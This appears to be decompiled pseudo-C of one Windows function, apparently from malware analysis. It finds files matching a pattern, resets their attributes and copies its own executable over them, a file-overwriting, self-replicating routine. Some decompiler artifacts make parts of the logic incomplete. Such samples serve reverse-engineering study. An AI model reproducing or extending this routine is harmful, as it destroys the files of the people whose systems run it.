extern char g_6c2140;

int VM_1()
{
    unsigned int *v0;  // [bp-0x390]
    unsigned int *v2;  // [bp-0x380]
    char v6;  // [bp-0x360]
    char v7;  // [bp-0x35c]
    char v8;  // [bp-0x330]
    char v9;  // [bp-0x10c]
    unsigned int v10;  // [bp-0x8]
    unsigned int *v12;  // eax
    unsigned int *v13;  // esi
    unsigned int v14;  // eax
    unsigned int v15;  // eax

    v10 = 3141592654 ^ &v6;
    GetModuleFileNameW(NULL, &v9, 0x100);
    v12 = FindFirstFileW(&g_6c2140, &v7);
    v0 = v12;
    if (v12 == -1)
    {
        security_check_cookie(v10 ^ &v6);
        return 1;
    }
    SetFileAttributesW(&v8, 128);
    while (true)
    {
        v13 = v0;
        CopyFileW(&v9, &v8, 0);
        v14 = FindNextFileW(v13, &v7);
        v2 = v13;
        if (!v14)
            break;
        SetFileAttributesW(&v8, 128);
        v0 = v2;
    }
    v15 = security_check_cookie(3141592654);
    return v15;
}
